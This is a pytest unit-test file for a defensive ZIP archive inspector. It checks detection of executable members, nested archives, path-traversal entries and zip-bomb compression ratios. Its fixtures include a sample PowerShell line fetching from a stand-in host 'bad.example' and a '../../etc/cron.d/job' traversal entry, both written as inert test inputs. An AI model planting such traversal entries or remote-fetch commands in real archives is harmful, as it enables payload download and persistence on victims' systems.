"""Unit tests for passive ZIP central-directory inspection and zip-bomb bounds."""

from __future__ import annotations

import io
import zipfile

import pytest

from app.analyzers.archive_inspector import inspect_zip_manifest


pytestmark = pytest.mark.unit


def _make_zip_bytes(entries: dict[str, bytes], *, compress: int = zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=compress) as zf:
        for name, content in entries.items():
            zf.writestr(name, content)
    return buf.getvalue()


def test_detects_executable_nested_archive_and_traversal_member() -> None:
    """Flag embedded scripts/EXEs, nested archives, and path traversal members inside ZIP."""
    zbytes = _make_zip_bytes(
        {
            "readme.txt": b"benign text",
            "payload/setup.ps1": b"Invoke-WebRequest https://bad.example",
            "inner.zip": b"PK\x03\x04dummy",
            "../../etc/cron.d/job": b"* * * * * echo hi",
        }
    )
    res = inspect_zip_manifest(zbytes)
    assert res.is_archive is True
    assert res.entry_count == 4
    assert res.contains_executable_member is True
    assert res.contains_nested_archive is True
    joined = " ".join(res.flagged_members)
    assert "exec:payload/setup.ps1" in joined
    assert "nested:inner.zip" in joined
    assert "traversal:../../etc/cron.d/job" in joined


def test_detects_high_compression_ratio_zip_bomb_and_skips_non_zip() -> None:
    """Detect inflated zero-byte repetition exceeding ratio bounds cleanly."""
    assert inspect_zip_manifest(b"%PDF-1.7\nnot-a-zip").is_archive is False

    # 200 KB of repetitive zeroes deflates to < 1 KB, exceeding 50x compression ratio threshold.
    bomb_like = _make_zip_bytes({"filler.txt": b"0" * (200 * 1024)})
    res = inspect_zip_manifest(bomb_like)
    assert res.is_archive is True
    assert res.compression_ratio > 50.0
    assert res.is_zip_bomb_suspect is True
